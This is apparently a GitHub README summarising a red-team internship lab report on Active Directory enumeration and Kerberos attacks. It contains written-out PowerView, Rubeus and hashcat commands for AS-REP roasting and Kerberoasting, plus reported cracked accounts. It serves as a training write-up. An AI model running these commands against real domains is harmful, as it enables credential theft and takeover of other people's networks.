<div align="center">

<img src="https://img.shields.io/badge/Cyberster-Red%20Team%20Internship-red?style=for-the-badge&logo=shield&logoColor=white"/>
<img src="https://img.shields.io/badge/Week-07-darkred?style=for-the-badge"/>
<img src="https://img.shields.io/badge/Track-Offensive%20Security-black?style=for-the-badge"/>

# 🛡️ Week 07 — Active Directory Enumeration & Kerberos Attacks
### Cyberster Red Team Internship

**Juraij Sadaqat | Roll No: CSI-B1-617**

</div>

---

## 📋 Overview

This repository contains the **Week 07 Technical Lab Report** from my Red Team Internship at **Cyberster**. This week focused on Active Directory architecture, enumeration techniques, and Kerberos-based credential attacks — all performed in an isolated, authorized lab environment.

---

## 📄 Full Report

| Document | Link |
|---|---|
| 📘 Week 07 Full Report (DOCX) | [📥 Click Here to View Report](https://github.com/juraijmughal378-png/Cyberster-Red-Team-Internship-Week-07-Active-Directory-Enumeration-Kerberos-Attacks/blob/main/Week07_AD_Kerberos_Report.docx) |

---

## 🎯 Tasks Covered

### ✅ Task 01 — Active Directory Architecture
Understanding the core building blocks of enterprise AD environments:
- Domain Controllers — NTDS.dit, Kerberos (port 88), NTLM fallback
- Global Catalog — Forest-wide object search (port 3268)
- Organizational Units — Delegation, GPO linking, nested hierarchy
- Group Policy Objects — LSDOU processing order, attacker persistence mechanism
- Protocol Breakdown — LDAP (389/636), SMB (445), RPC (135+dynamic)
- Forest & Tree Architecture — The ultimate Red Team target

---

### ✅ Task 02 — Active Directory Enumeration

Mapping the entire domain silently using only legitimate authenticated queries:

| Tool | Purpose | Result |
|---|---|---|
| **PowerView** | Enumerate users, groups, computers | Full domain map |
| **Invoke-UserHunter** | Find active Domain Admin sessions | Admin session on Salsa.acme.local identified |
| **SharpHound** | Collect all AD objects | 85,162 objects in under 6 minutes |
| **BloodHound** | Visualize attack paths | Shortest path to Domain Admin found |
| **LDAPPER** | Direct LDAP SPN queries | SQLAdminSAN account with MSSQLSvc SPNs discovered |

**Key PowerView Commands Used:**
```powershell
Import-Module .\PowerView.ps1
Get-NetUser | Select-Object samaccountname, description, pwdlastset
Get-NetComputer | Select-Object name, operatingsystem, dnshostname
Get-NetGroup -GroupName 'Domain Admins' | Get-NetGroupMember
Get-NetUser -UACFilter DONT_REQ_PREAUTH
Invoke-UserHunter
```

---

### ✅ Task 03 — AS-REP Roasting

Exploiting accounts with Kerberos pre-authentication disabled — no credentials required to begin:

```powershell
# Step 1: Identify vulnerable accounts
Get-NetUser -UACFilter DONT_REQ_PREAUTH

# Step 2: Request AS-REP hash using Rubeus
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep_hashes.txt

# Step 3: Crack offline with Hashcat (Mode 18200)
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

**Result:** Accounts john.smith and svcadcs compromised — hashes cracked in under 20 seconds on GPU hardware.

---

### ✅ Task 04 — Kerberoasting

Requesting TGS tickets for SPN-registered service accounts and cracking them completely offline:

```powershell
# Step 1: Enumerate SPN accounts via LDAP
Get-NetUser -SPN | Select-Object samaccountname, serviceprincipalname

# Step 2: Request TGS tickets
.\Rubeus.exe kerberoast /format:hashcat /outfile:tgs_hashes.txt

# Step 3: Crack offline with Hashcat (Mode 13100)
hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt -r best64.rule
```

**Result:** SQLAdminSAN service account cracked — access to multiple MSSQLSvc instances across the domain. Zero additional network traffic generated after the initial TGS request.

---

## ⚔️ Complete Attack Chain
